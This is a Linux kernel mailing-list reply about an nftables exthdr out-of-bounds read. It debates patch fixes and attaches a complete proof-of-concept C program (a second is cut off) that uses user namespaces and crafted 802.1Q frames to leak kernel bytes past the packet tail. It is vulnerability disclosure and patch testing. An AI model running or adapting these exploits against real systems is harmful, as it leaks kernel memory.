Authentication-Results: smtp.subspace.kernel.org; arc=none smtp.remote-ip=74.125.82.181
ARC-Seal: i=1; d=subspace.kernel.org; s=arc20261015; a=rsa-sha256; cv=none;
	t=1795917127;
	b=kcg5gu8/euERIKXsEw2N1jOoqYUaLWrNp2W1c5dJ9CiZ9mf16lXgxnAvEFO0RO4EKt2y
	 qrG0osPOmWPtjrQIWJeWnvM8KFSu66uCQIs8FErKt7uvF8OtEpb0m0OkNByOnknrqW+lJ
	 3LFmgUM40ibEEdE87Sk2cMmUQrO+J9Opp7OTnUkQfRbRTJJ04ZLbfUR2zmCBKvBxvOnr5
	 2vsE8VR0f5l1SDcnHCkw6HD4ORKxYmCdFlfKks932kgYK7etCCoZ0KAIwmRaXDSc5vFmK
	 qdrb1s3jy1GPdF8FYcOC6TUidfCGPxpehXOx8nyO0e/nxBwfycBONBkYvR+4y92Hvhg==
ARC-Message-Signature: i=1; d=subspace.kernel.org; s=arc20261015;
	a=rsa-sha256; c=relaxed/relaxed; t=1795917127;
	h=DMARC-Filter:Received:DKIM-Signature:X-Google-DKIM-Signature:
	 X-Forwarded-Encrypted:X-Gm-Message-State:X-Gm-Gg:X-Received:Received:
	 Date:From:To:Cc:Subject:Message-ID:References:MIME-Version:
	 Content-Type:Content-Disposition:Content-Transfer-Encoding:
	 In-Reply-To;
	bh=htPW3XsqMTo3NYy+z8GY6os1dL7p1GeJffe4p6I7fIk=;
	b=vR8SalRZseLtG0AWtR2ZMv6FgDnDPGuwlDbxlQFLWOwagiYrzgkeNghsm51sdcrRhjYq
	 U/dHNaEtBWAhOSxDp4Dr+Fc+Y3bck9jaP/uA6E8rJYHKHgo3gXJXejP7nc0fX/AbTRTO1
	 FBjNxwAW6QW8QbOryfy1lBju9msMmSTTWYCB7CP4RdJr+U827no4qYjvydro2QLWl+X/v
	 wMuBj85IYegK7nqfbVGZigrePj5ow1b54EeZ+WxK0fiXF4vCV9VlHTKX6PvMMJvNcy/+D
	 wezy7qt2iaAfKoafwswq1wUMLk3vi9fY4CCISIgodxkfKny3VonG9DsAMKp3Y1Qvlpg==
ARC-Authentication-Results: i=1; smtp.subspace.kernel.org; 
	dmarc=pass header.from=asu.edu;
	spf=pass smtp.mailfrom=asu.edu;
	dkim=pass header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=YncBKv4Q;
	arc=none smtp.remote-ip=74.125.82.181
Received: from mail-dy1-f181.google.com (mail-dy1-f181.google.com [74.125.82.181])
	(using TLSv1.3 with cipher TLS_AES_128_GCM_SHA256 (128/128 bits)
	 key-exchange X25519 server-signature ECDSA (prime256v1) server-digest SHA256)
	(No client certificate requested)
	by smtp.subspace.kernel.org (Postfix) with ESMTPS id E0B4B606A31C
	for <netfilter-devel@vger.kernel.org>; Sun, 29 Nov 2026 01:52:04 +0000 (UTC)
DMARC-Filter: OpenDMARC Filter v1.4.2 smtp.subspace.kernel.org E0B4B606A31C
Authentication-Results: smtp.subspace.kernel.org; dmarc=pass (p=none dis=none) header.from=asu.edu
Authentication-Results: smtp.subspace.kernel.org; spf=pass smtp.mailfrom=asu.edu
Authentication-Results: smtp.subspace.kernel.org;
	dkim=pass (2048-bit key) header.d=asu.edu header.i=@asu.edu header.a=rsa-sha256 header.s=google header.b=YncBKv4Q
Received: by mail-dy1-f181.google.com with SMTP id 5a478bee46e88-385d8a00598so15297901eec.1
        for <netfilter-devel@vger.kernel.org>; Sat, 28 Nov 2026 17:52:04 -0800 (PST)
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=asu.edu; s=google; t=1795917124; x=1796521924; darn=vger.kernel.org;
        h=in-reply-to:content-transfer-encoding:content-disposition
         :content-type:mime-version:references:message-id:subject:cc:to:from
         :date:from:to:cc:subject:date:message-id:reply-to:content-type;
        bh=htPW3XsqMTo3NYy+z8GY6os1dL7p1GeJffe4p6I7fIk=;
        b=YncBKv4Q8Me1GdvMuT+WEZP/1IwFpZ+cVDx5rUIYznYWUIoqKssGwCRBArMZv+xfzM
         n8X2vT+ezQV9Kl9UAA6oO4lpEso7Ro04NkYS/vnCEiPNlLxhrTpR7Vo7Bo/8v3+sGsLS
         VWN9x/JGlF7HNw6g+6iQNDm51/ZuuRqe8L5MryGuqzuOCBE9IwnmTRckDT772ZiM8CQO
         X35+lVr1MNobynKJIUzANNSNCx2zL9FshzP3T9NmeZLymECG60l+8E1/bFXU+54x+hsn
         tqxipJ2LIK2KlHkgQ65/2UfdJI5l/m46BkPjt6+U66MFtATT8PpxvJuf7oe8qfZHgbG/
         UNsA==
X-Google-DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed;
        d=1e100.net; s=20260707; t=1795917124; x=1796521924;
        h=in-reply-to:content-transfer-encoding:content-disposition
         :content-type:mime-version:references:message-id:subject:cc:to:from
         :date:x-gm-gg:x-gm-message-state:from:to:cc:subject:date:message-id
         :reply-to:content-type;
        bh=htPW3XsqMTo3NYy+z8GY6os1dL7p1GeJffe4p6I7fIk=;
        b=ah2p3c/u8a2jGMH4bYx9NGKAOZ3d/6Am5pYv0bIPn02OeHbvWFLVOklWO9fHhtxgf2
         e9K6ldFrJmsExDf6KK0mPJynmUswFw3PeCLyXT8FtMH0z7riZ9YsQrsvGn2GNWRcqLLw
         DLN3jFezrwPhnGByroZt12Tr5HxwsuF6ONxlCjcP3vVW8633WmW8BByWcdgYaUMIntDd
         8G63frvWdzAdZ4IhtknztsiGY0JhFYdYw6de4Hk8zglQK/H6wqvovnoHAEHv/eezqDi4
         SGgFtZxKVtidaFtO8HTJErR4ZRHvHZaYXuHzHiH+QE769TwuiXyIZhFUTKDPyacOZbi9
         Yp9A==
X-Forwarded-Encrypted: i=1; AL+hErFnnGCO0np8CX6E5TPzU6DliY5nHD/33I9bYH3xY1fC8Gh5hSliZFbMO63l5NkAquIeS9ofEqdjz+mFYMS02U4=@vger.kernel.org
X-Gm-Message-State: APuU4Z9eqrQNTzThSOfdOKmPQL1UibZy1Z8k9rfMLzbKNCME+TBW14Tf
	ifcnd+x38OUAgbmkFg2nNzy+DBKlAkLEuOoA8+zCmSz+7+DNIiyWU9zAW2kyrYXaWQ==
X-Gm-Gg: AZFdTZdBbZXLXyB4Ee4netf0eukoF6j/1karn4uM9qWYz6I8hReQTCXZIclLRIdu22V
	dUr2op9wGoDxQ3c9DPdMrOhXNrJzFdX4duP9oS4F207rCRkyZPIXM+Ma4Ke1TD+6A2UWPtI8eHU
	rkn2Ev91KpOwIeNeEq2qzkRfilXx0SbUxxV5ccVSpFyOrmRX6JBP0jL6ZQUvyRHH4lu/WB4NReL
	JKuOFsSLZPDR6F56LuiIM7Wep3YKXD55txBUkPCAQ041bFVQnVijajtdViZ3KspyLhvKwPlnQsl
	mBvss4OEgFhHir5WKyNk+/vkOrVU4ggpptaz085/I6keGyHUWqCa3GeI8gpw5gCWyBrogeA8laT
	+UZZ5v26dEGNP3qP0HNy3Ownh3D3MR84KhJHecHTkWvIXmdXeuSvWyNtGWGMvo+mE7CN0y3olYT
	hrJmhpXCTWKZVWKBCFu7mAESFVGd2psglFtMoL6KW5cn63zDtlLxysKcNwxBlHNd1ffIiLxCBwN
	vOIOHu00bEGmpyE/hPer7M3KO6QDsKpqqNREaGoqM5JBYFtkkv14HigZdW9iVNYVQs7yXvd3yOn
	JTvz0yk/T5C6JIdgE/xaYeQqCAajMow3YEowEZMEPESzx8RB2X7xa2ZfjMMMs2Tyyw==
X-Received: by 2002:a05:7022:3f0d:b0:16c:3408:760b with SMTP id a92af1059eb24-1b5568dabf1mr28189392c88.32.1795917123647;
        Sat, 28 Nov 2026 17:52:03 -0800 (PST)
Received: from p1 (209-147-138-4.nat.asu.edu. [209.147.138.4])
        by smtp.gmail.com with ESMTPSA id a92af1059eb24-1b5569bffd2sm62984921c88.0.2026.11.28.17.52.02
        (version=TLS1_3 cipher=TLS_AES_256_GCM_SHA384 bits=256/256);
        Sat, 28 Nov 2026 17:52:03 -0800 (PST)
Date: Sat, 28 Nov 2026 18:52:01 -0700
From: Xiang Mei <xmei5@asu.edu>
To: Pablo Neira Ayuso <pablo@netfilter.org>
Cc: Florian Westphal <fw@strlen.de>, Phil Sutter <phil@nwl.cc>, 
	"David S. Miller" <davem@davemloft.net>, Eric Dumazet <edumazet@kernel.org>, 
	Jakub Kicinski <kuba@kernel.org>, Paolo Abeni <pabeni@redhat.com>, 
	Willem de Bruijn <willemb@google.com>, Simon Horman <horms@kernel.org>, netfilter-devel@vger.kernel.org, 
	coreteam@netfilter.org, netdev@vger.kernel.org, linux-kernel@vger.kernel.org, 
	stable@vger.kernel.org, co+85229ab197510ca7@bugs.sh
Subject: Re: [PATCH nf] netfilter: nft_exthdr: pull the IPv6 header before
 ipv6_find_hdr()
Message-ID: <buheyca6gv7q5tzmu5k4obrujqyglz7afrdu42p44xouinykxi@fk267ktzkz3w>
References: <20261126001151.13793-1-xmei5@asu.edu>
 <awd9f47inahmDWRP@chamomile>
 <awd_r2mOR7xuYzh4@chamomile>
 <CAPpSM+TTd7sQvAjDS_u69xLNwtPgFrr23dxi8yKgRPfqosfjUQ@mail.gmail.com>
 <aweYPz6oQlIYXddC@chamomile>
X-Mailing-List: netfilter-devel@vger.kernel.org
List-Id: <netfilter-devel.vger.kernel.org>
List-Post: <mailto:netfilter-devel@vger.kernel.org>
List-Help: <mailto:netfilter-devel+help@vger.kernel.org>
List-Subscribe: <mailto:netfilter-devel+subscribe@vger.kernel.org>
List-Unsubscribe: <mailto:netfilter-devel+unsubscribe@vger.kernel.org>
List-Owner: <mailto:netfilter-devel+owner@vger.kernel.org>
Precedence: list
MIME-Version: 1.0
Content-Type: text/plain; charset=utf-8
Content-Disposition: inline
Content-Transfer-Encoding: 8bit
In-Reply-To: <aweYPz6oQlIYXddC@chamomile>

On Thu, Nov 26, 2026 at 03:23:59AM +0100, Pablo Neira Ayuso wrote:
> On Wed, Nov 25, 2026 at 06:43:35PM -0700, Xiang Mei wrote:
> > On Wed, Nov 25, 2026 at 5:39 PM Pablo Neira Ayuso <pablo@netfilter.org> wrote:
> > >
> > > On Thu, Nov 26, 2026 at 01:29:55AM +0100, Pablo Neira Ayuso wrote:
> > > > On Wed, Nov 25, 2026 at 05:11:51PM -0700, Xiang Mei wrote:
> > > [...]
> > > > > Pull the header before the call, as act_ct, virtio_net_hdr_to_skb() and
> > > > > nft_set_pktinfo_ipv6_ingress() already do.
> > >
> > > I prefer this patch (see attachment).
> > >
> > > Please, don't take, I will submit it myself including your
> > > Reported-by: tag.
> > >
> > > Thanks.
> > 
> > Sorry, I replied only to Pablo earlier. A resend of my test:
> > 
> > Thanks for the patch. I have just tested it agaist the PoC (attached to
> > this mail) but it still leaks.
> > 
> > The 18-byte 802.1Q frame still makes ipv6_find_hdr() read past the
> > tail, same as the unpatched kernel. The pull in validate fails, we
> > fall back to nft_set_pktinfo_unspec(), and nft_do_chain_netdev() still
> > runs the chain, so exthdr gets called with only the skb->protocol
> > check.
> 
> I think nft_pktinfo provides enough information to skip this skbuff in
> nft_exthdr, there is pkt->ethertype which can be used for this
> purpose, which should be zero in this case.
> 
> diff --git a/net/netfilter/nft_exthdr.c b/net/netfilter/nft_exthdr.c
> index 861bab93f435..448b9ecde1f0 100644
> --- a/net/netfilter/nft_exthdr.c
> +++ b/net/netfilter/nft_exthdr.c
> @@ -52,7 +52,7 @@ static void nft_exthdr_ipv6_eval(const struct nft_expr *expr,
>         unsigned int offset = 0;
>         int err;
>  
> -       if (pkt->skb->protocol != htons(ETH_P_IPV6))
> +       if (pkt->ethertype != htons(ETH_P_IPV6))
>                 goto err;
>  
>         err = ipv6_find_hdr(pkt->skb, &offset, priv->type, NULL, NULL);
> @@ -146,7 +146,7 @@ static void nft_exthdr_ipv4_eval(const struct nft_expr *expr,
>         unsigned int offset;
>         int err;
>  
> -       if (skb->protocol != htons(ETH_P_IP))
> +       if (pkt->ethertype != htons(ETH_P_IP))
>                 goto err;
>  
>         err = ipv4_find_option(nft_net(pkt), skb, &offset, priv->type);

pkt->ethertype is not zero here, nft_set_pktinfo_unspec() sets it to
skb->protocol. I tested it and the PoC still leaks.

pkt->flags works:

        if (!(pkt->flags & NFT_PKTINFO_L4PROTO) ||
            pkt->ethertype != htons(ETH_P_IPV6))
                goto err;

But validate also needs to pull from the network header, not from
skb->data. On egress skb->data is the link layer header, so on an
ip6gre device (hard_header_len 44) pskb_may_pull(skb, 40) does nothing
and the header is still not linear. I wrote a second PoC for this.

With

        if (!pskb_network_may_pull(pkt->skb, nhoff + sizeof(*ip6h)))
                return -1;
        ip6h = (struct ipv6hdr *)(skb_network_header(pkt->skb) + nhoff);

(same for ipv4) plus the flags check, both PoCs are fixed here.
Both PoCs attached.

Thanks,
Xiang

---PoC1---
```c
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <grp.h>
#include <sys/prctl.h>
#include <net/if.h>
#include <arpa/inet.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

#define NFNL_SUBSYS_NFTABLES	10
#define NFNL_MSG_BATCH_BEGIN	16
#define NFNL_MSG_BATCH_END	17
#define NFT_MSG_NEWTABLE	0
#define NFT_MSG_NEWCHAIN	3
#define NFT_MSG_NEWRULE		6
#define NFT_MSG_GETRULE		7
#define NFTA_TABLE_NAME		1
#define NFTA_CHAIN_TABLE	1
#define NFTA_CHAIN_NAME		3
#define NFTA_CHAIN_HOOK		4
#define NFTA_CHAIN_TYPE		7
#define NFTA_HOOK_HOOKNUM	1
#define NFTA_HOOK_PRIORITY	2
#define NFTA_HOOK_DEV		3
#define NFTA_RULE_TABLE		1
#define NFTA_RULE_CHAIN		2
#define NFTA_RULE_EXPRESSIONS	4
#define NFTA_RULE_USERDATA	7
#define NFTA_LIST_ELEM		1
#define NFTA_EXPR_NAME		1
#define NFTA_EXPR_DATA		2
#define NFTA_EXTHDR_DREG	1
#define NFTA_EXTHDR_TYPE	2
#define NFTA_EXTHDR_OFFSET	3
#define NFTA_EXTHDR_LEN		4
#define NFTA_EXTHDR_FLAGS	5
#define NFT_EXTHDR_F_PRESENT	1
#define NFTA_CMP_SREG		1
#define NFTA_CMP_OP		2
#define NFTA_CMP_DATA		3
#define NFTA_DATA_VALUE		1
#define NFTA_COUNTER_PACKETS	2
#define NFPROTO_NETDEV		5
#define NFT_REG_1		1
#ifndef NETLINK_NETFILTER
#define NETLINK_NETFILTER	12
#endif

#define ROUNDS		64

struct nfgen { uint8_t family, version; uint16_t res_id; };

static int nl, pfd, ifi;
static uint32_t seq = 1;
static uint64_t cnt[256];

static void die(const char *m) { fprintf(stderr, "[-] %s: %s\n", m, strerror(errno)); exit(1); }

static char *put(char *p, int type, const void *d, int len)
{
	struct nlattr *a = (struct nlattr *)p;

	a->nla_type = type;
	a->nla_len = NLA_HDRLEN + len;
	memcpy(p + NLA_HDRLEN, d, len);
	memset(p + NLA_HDRLEN + len, 0, NLA_ALIGN(len) - len);
	return p + NLA_ALIGN(a->nla_len);
}
static char *put_str(char *p, int t, const char *s) { return put(p, t, s, strlen(s) + 1); }
static char *put_be32(char *p, int t, uint32_t v) { v = htonl(v); return put(p, t, &v, 4); }
static char *nest(char **p, int type)
{
	struct nlattr *a = (struct nlattr *)*p;

	a->nla_type = type | NLA_F_NESTED;
	*p += NLA_HDRLEN;
	return (char *)a;
}
static void nest_end(char *a, char *p) { ((struct nlattr *)a)->nla_len = p - a; }

/* ---------------------------------------------------------------- setup */

static void write_file(const char *path, const char *s)
{
	int fd = open(path, O_WRONLY);

	if (fd < 0 || write(fd, s, strlen(s)) < 0)
		die(path);
	close(fd);
}

static void enter_ns(void)
{
	char map[32];
	uid_t uid = getuid();
	gid_t gid = getgid();

	if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0)
		die("unshare");
	write_file("/proc/self/setgroups", "deny");
	snprintf(map, sizeof(map), "0 %d 1", uid);
	write_file("/proc/self/uid_map", map);
	snprintf(map, sizeof(map), "0 %d 1", gid);
	write_file("/proc/self/gid_map", map);
}

static void rtnl_veth(void)
{
	char buf[512] = {}, *p, *li, *id, *peer;
	struct nlmsghdr *h = (struct nlmsghdr *)buf;
	int fd = socket(AF_NETLINK, SOCK_RAW, NETLINK_ROUTE);

	h->nlmsg_type = RTM_NEWLINK;
	h->nlmsg_flags = NLM_F_REQUEST | NLM_F_CREATE | NLM_F_EXCL;
	p = (char *)NLMSG_DATA(h) + NLMSG_ALIGN(sizeof(struct ifinfomsg));
	p = put_str(p, IFLA_IFNAME, "vp0");
	li = nest(&p, IFLA_LINKINFO);
	p = put(p, IFLA_INFO_KIND, "veth", 4);
	id = nest(&p, IFLA_INFO_DATA);
	peer = nest(&p, 1 /* VETH_INFO_PEER */);
	p += sizeof(struct ifinfomsg);
	p = put_str(p, IFLA_IFNAME, "vp1");
	nest_end(peer, p);
	nest_end(id, p);
	nest_end(li, p);
	h->nlmsg_len = p - buf;
	if (fd < 0 || send(fd, buf, h->nlmsg_len, 0) < 0)
		die("RTM_NEWLINK");
	close(fd);
}

static void link_up(const char *name)
{
	struct ifreq ifr = {};
	int fd = socket(AF_INET, SOCK_DGRAM, 0);

	strncpy(ifr.ifr_name, name, IFNAMSIZ - 1);
	if (ioctl(fd, SIOCGIFFLAGS, &ifr) < 0)
		die("SIOCGIFFLAGS");
	ifr.ifr_flags |= IFF_UP;
	if (ioctl(fd, SIOCSIFFLAGS, &ifr) < 0)
		die("SIOCSIFFLAGS");
	close(fd);
}

/* ------------------------------------------------------------- nftables */

static char *msg(char *cur, int type, int flags)
{
	struct nlmsghdr *h = (struct nlmsghdr *)cur;
	struct nfgen *g = (struct nfgen *)NLMSG_DATA(h);

	memset(h, 0, NLMSG_HDRLEN + sizeof(*g));
	h->nlmsg_type = (NFNL_SUBSYS_NFTABLES << 8) | type;
	h->nlmsg_flags = NLM_F_REQUEST | flags;
	h->nlmsg_seq = ++seq;
	g->family = NFPROTO_NETDEV;
	return cur + NLMSG_HDRLEN + sizeof(*g);
}
static char *msg_end(char *cur, char *p) { ((struct nlmsghdr *)cur)->nlmsg_len = p - cur; return p; }
static char *batch(char *cur, int type)
{
	struct nlmsghdr *h = (struct nlmsghdr *)cur;
	struct nfgen *g = (struct nfgen *)NLMSG_DATA(h);

	memset(h, 0, NLMSG_HDRLEN + sizeof(*g));
	h->nlmsg_type = type;
	h->nlmsg_flags = NLM_F_REQUEST;
	h->nlmsg_seq = ++seq;
	h->nlmsg_len = NLMSG_HDRLEN + sizeof(*g);
	g->res_id = htons(NFNL_SUBSYS_NFTABLES);
	return cur + h->nlmsg_len;
}

static void nft_commit(char *buf, char *end)
{
	char rb[8192];
	int n;

	if (send(nl, buf, end - buf, 0) < 0)
		die("nft send");
	while ((n = recv(nl, rb, sizeof(rb), MSG_DONTWAIT)) > 0) {
		struct nlmsghdr *r = (struct nlmsghdr *)rb;

		for (; NLMSG_OK(r, n); r = NLMSG_NEXT(r, n)) {
			struct nlmsgerr *e = (struct nlmsgerr *)NLMSG_DATA(r);

			if (r->nlmsg_type == NLMSG_ERROR && e->error) {
				errno = -e->error;
				die("nft batch");
			}
		}
	}
}

static char *rule(char *cur, int t)
{
	uint8_t ud = t, one = 1;
	char *p, *ex, *e, *d, *v;

	p = msg(cur, NFT_MSG_NEWRULE, NLM_F_CREATE | NLM_F_APPEND | NLM_F_ACK);
	p = put_str(p, NFTA_RULE_TABLE, "t");
	p = put_str(p, NFTA_RULE_CHAIN, "c");
	p = put(p, NFTA_RULE_USERDATA, &ud, 1);
	ex = nest(&p, NFTA_RULE_EXPRESSIONS);

	e = nest(&p, NFTA_LIST_ELEM);			/* exthdr ipv6 type t exists */
	p = put_str(p, NFTA_EXPR_NAME, "exthdr");
	d = nest(&p, NFTA_EXPR_DATA);
	p = put_be32(p, NFTA_EXTHDR_DREG, NFT_REG_1);
	p = put(p, NFTA_EXTHDR_TYPE, &ud, 1);
	p = put_be32(p, NFTA_EXTHDR_OFFSET, 0);
	p = put_be32(p, NFTA_EXTHDR_LEN, 1);
	p = put_be32(p, NFTA_EXTHDR_FLAGS, NFT_EXTHDR_F_PRESENT);
	nest_end(d, p);
	nest_end(e, p);

	e = nest(&p, NFTA_LIST_ELEM);			/* cmp reg1 == 1 */
	p = put_str(p, NFTA_EXPR_NAME, "cmp");
	d = nest(&p, NFTA_EXPR_DATA);
	p = put_be32(p, NFTA_CMP_SREG, NFT_REG_1);
	p = put_be32(p, NFTA_CMP_OP, 0 /* NFT_CMP_EQ */);
	v = nest(&p, NFTA_CMP_DATA);
	p = put(p, NFTA_DATA_VALUE, &one, 1);
	nest_end(v, p);
	nest_end(d, p);
	nest_end(e, p);

	e = nest(&p, NFTA_LIST_ELEM);			/* counter */
	p = put_str(p, NFTA_EXPR_NAME, "counter");
	nest_end(e, p);

	nest_end(ex, p);
	return msg_end(cur, p);
}

static void nft_setup(void)
{
	static char buf[65536];
	char *cur, *p, *hk;
	int t = 0, i;

	nl = socket(AF_NETLINK, SOCK_RAW, NETLINK_NETFILTER);
	if (nl < 0)
		die("NETLINK_NETFILTER");

	cur = batch(buf, NFNL_MSG_BATCH_BEGIN);
	p = msg(cur, NFT_MSG_NEWTABLE, NLM_F_CREATE | NLM_F_ACK);
	p = put_str(p, NFTA_TABLE_NAME, "t");
	cur = msg_end(cur, p);
	p = msg(cur, NFT_MSG_NEWCHAIN, NLM_F_CREATE | NLM_F_ACK);
	p = put_str(p, NFTA_CHAIN_TABLE, "t");
	p = put_str(p, NFTA_CHAIN_NAME, "c");
	p = put_str(p, NFTA_CHAIN_TYPE, "filter");
	hk = nest(&p, NFTA_CHAIN_HOOK);
	p = put_be32(p, NFTA_HOOK_HOOKNUM, 0 /* NF_NETDEV_INGRESS */);
	p = put_be32(p, NFTA_HOOK_PRIORITY, 0);
	p = put_str(p, NFTA_HOOK_DEV, "vp1");
	nest_end(hk, p);
	cur = msg_end(cur, p);
	cur = batch(cur, NFNL_MSG_BATCH_END);
	nft_commit(buf, cur);

	while (t < 256) {
		cur = batch(buf, NFNL_MSG_BATCH_BEGIN);
		for (i = 0; i < 32 && t < 256; i++)
			cur = rule(cur, t++);
		cur = batch(cur, NFNL_MSG_BATCH_END);
		nft_commit(buf, cur);
	}
}

/* nf_tables dumps nests without NLA_F_NESTED, so walk the levels by hand */
#define for_each_nla(x, a, len, rem)						\
	for (x = (struct nlattr *)(a), rem = (len);				\
	    rem >= NLA_HDRLEN && x->nla_len >= NLA_HDRLEN && x->nla_len <= rem; \
	    rem -= NLA_ALIGN(x->nla_len),					\
	    x = (struct nlattr *)((char *)x + NLA_ALIGN(x->nla_len)))
#define NLA_DATA(x)	((char *)(x) + NLA_HDRLEN)
#define NLA_LEN(x)	((x)->nla_len - NLA_HDRLEN)

/* rule -> userdata (T) and expressions/elem/data/COUNTER_PACKETS */
static void parse_rule(char *a, int len)
{
	struct nlattr *r, *el, *ex, *c;
	int r1, r2, r3, r4, t = -1;
	uint64_t pk = 0;

	for_each_nla(r, a, len, r1) {
		if (r->nla_type == NFTA_RULE_USERDATA)
			t = (uint8_t)NLA_DATA(r)[0];
		if (r->nla_type != NFTA_RULE_EXPRESSIONS)
			continue;
		for_each_nla(el, NLA_DATA(r), NLA_LEN(r), r2) {
			bool counter = false;

			for_each_nla(ex, NLA_DATA(el), NLA_LEN(el), r3) {
				if (ex->nla_type == NFTA_EXPR_NAME)
					counter = !strcmp(NLA_DATA(ex), "counter");
				else if (ex->nla_type == NFTA_EXPR_DATA && counter)
					for_each_nla(c, NLA_DATA(ex), NLA_LEN(ex), r4)
						if (c->nla_type == NFTA_COUNTER_PACKETS)
							pk = be64toh(*(uint64_t *)NLA_DATA(c));
			}
		}
	}
	if (t >= 0)
		cnt[t] = pk;
}

static void read_counters(void)
{
	static char rb[1 << 18];
	char buf[256], *p = msg(buf, NFT_MSG_GETRULE, NLM_F_DUMP);
	int n;

	p = put_str(p, NFTA_RULE_TABLE, "t");
	msg_end(buf, p);
	if (send(nl, buf, ((struct nlmsghdr *)buf)->nlmsg_len, 0) < 0)
		die("GETRULE");
	while ((n = recv(nl, rb, sizeof(rb), 0)) > 0) {
		struct nlmsghdr *r = (struct nlmsghdr *)rb;

		for (; NLMSG_OK(r, n); r = NLMSG_NEXT(r, n)) {
			char *a = (char *)NLMSG_DATA(r) + sizeof(struct nfgen);

			if (r->nlmsg_type == NLMSG_DONE || r->nlmsg_type == NLMSG_ERROR)
				return;
			parse_rule(a, (char *)r + r->nlmsg_len - a);
		}
	}
}

/* --------------------------------------------------------------- probes */

static void tx(const unsigned char *f, int len, uint16_t proto)
{
	struct sockaddr_ll sll = {};

	sll.sll_family = AF_PACKET;
	sll.sll_ifindex = ifi;
	sll.sll_protocol = htons(proto);
	sll.sll_halen = ETH_ALEN;
	if (sendto(pfd, f, len, 0, (struct sockaddr *)&sll, sizeof(sll)) < 0)
		die("sendto");
}

int main(void)
{
	unsigned char probe[18] = {
		0xff, 0xff, 0xff, 0xff, 0xff, 0xff, 0x02, 0x02, 0x02, 0x02, 0x02, 0x02,
		0x81, 0x00,		/* ETH_P_8021Q */
		0x00, 0x64,		/* vid 100 */
		0x86, 0xdd,		/* inner: ETH_P_IPV6, then nothing */
	};
	uint64_t before[256];
	cpu_set_t cs;
	int r, t, hit = 0;

	setvbuf(stdout, NULL, _IONBF, 0);
	CPU_ZERO(&cs);
	CPU_SET(0, &cs);
	sched_setaffinity(0, sizeof(cs), &cs);

	if (getuid() == 0) {			/* drop to an unprivileged user */
		setgroups(0, NULL);
		if (setresgid(1000, 1000, 1000) || setresuid(1000, 1000, 1000))
			die("drop privileges");
		prctl(PR_SET_DUMPABLE, 1);	/* lets us write our own uid_map */
	}
	printf("[*] uid=%d\n", getuid());
	enter_ns();
	/* keep IPv6 autoconf traffic off the veths */
	write_file("/proc/sys/net/ipv6/conf/all/disable_ipv6", "1");
	write_file("/proc/sys/net/ipv6/conf/default/disable_ipv6", "1");
	rtnl_veth();
	link_up("vp0");
	link_up("vp1");
	nft_setup();

	pfd = socket(AF_PACKET, SOCK_RAW, 0);
	ifi = if_nametoindex("vp0");
	if (pfd < 0 || !ifi)
		die("AF_PACKET");


	printf("[*] sending %d 18-byte 802.1Q probes with no IPv6 header\n", ROUNDS);
	read_counters();
	memcpy(before, cnt, sizeof(before));
	for (r = 0; r < ROUNDS; r++) {
		tx(probe, sizeof(probe), ETH_P_8021Q);
		usleep(20000);
	}
	read_counters();
	for (t = 0; t < 256; t++) {
		if (cnt[t] == before[t])
			continue;
		printf("    rule 0x%02x fired %llu/%d: kernel read byte 0x%02x past skb tail\n",
		      t, (unsigned long long)(cnt[t] - before[t]), ROUNDS, t);
		hit += cnt[t] - before[t];
	}
	printf("[%c] %d/%d probes leaked a byte from past the end of the packet\n",
	      hit ? '+' : '-', hit, ROUNDS);
	return !hit;
}
```

---PoC2---
```c
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <grp.h>
#include <sys/prctl.h>
#include <net/if.h>
#include <arpa/inet.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>

#define NFNL_SUBSYS_NFTABLES	10
#define NFNL_MSG_BATCH_BEGIN	16
#define NFNL_MSG_BATCH_END	17
#define NFT_MSG_NEWTABLE	0
#define NFT_MSG_NEWCHAIN	3
#define NFT_MSG_NEWRULE		6
#define NFT_MSG_GETRULE		7
#define NFTA_TABLE_NAME		1
#define NFTA_CHAIN_TABLE	1
#define NFTA_CHAIN_NAME		3
#define NFTA_CHAIN_HOOK		4
#define NFTA_CHAIN_TYPE		7
#define NFTA_HOOK_HOOKNUM	1
#define NFTA_HOOK_PRIORITY	2
#define NFTA_HOOK_DEV		3
#define NFTA_RULE_TABLE		1
#define NFTA_RULE_CHAIN		2
#define NFTA_RULE_EXPRESSIONS	4
#define NFTA_RULE_USERDATA	7
#define NFTA_LIST_ELEM		1
#define NFTA_EXPR_NAME		1
#define NFTA_EXPR_DATA		2
#define NFTA_EXTHDR_DREG	1
#define NFTA_EXTHDR_TYPE	2
#define NFTA_EXTHDR_OFFSET	3
#define NFTA_EXTHDR_LEN		4
#define NFTA_EXTHDR_FLAGS	5
#define NFT_EXTHDR_F_PRESENT	1
#define NFTA_CMP_SREG		1
#define NFTA_CMP_OP		2
#define NFTA_CMP_DATA		3
#define NFTA_DATA_VALUE		1
#define NFTA_COUNTER_PACKETS	2
#define NFPROTO_NETDEV		5
#define NFT_REG_1		1
#ifndef NETLINK_NETFILTER
#define NETLINK_NETFILTER	12
#endif

#define ROUNDS		64

struct nfgen { uint8_t family, version; uint16_t res_id; };

static int nl, pfd, ifi;
static uint32_t seq = 1;
static uint64_t cnt[256];

static void die(const char *m) { fprintf(stderr, "[-] %s: %s\n", m, strerror(errno)); exit(1); }

static char *put(char *p, int type, const void *d, int len)
{
	struct nlattr *a = (struct nlattr *)p;

	a->nla_type = type;
	a->nla_len = NLA_HDRLEN + len;
	memcpy(p + NLA_HDRLEN, d, len);
	memset(p + NLA_HDRLEN + len, 0, NLA_ALIGN(len) - len);
	return p + NLA_ALIGN(a->nla_len);
}
static char *put_str(char *p, int t, const char *s) { return put(p, t, s, strlen(s) + 1); }
static char *put_be32(char *p, int t, uint32_t v) { v = htonl(v); return put(p, t, &v, 4); }
static char *nest(char **p, int type)
{
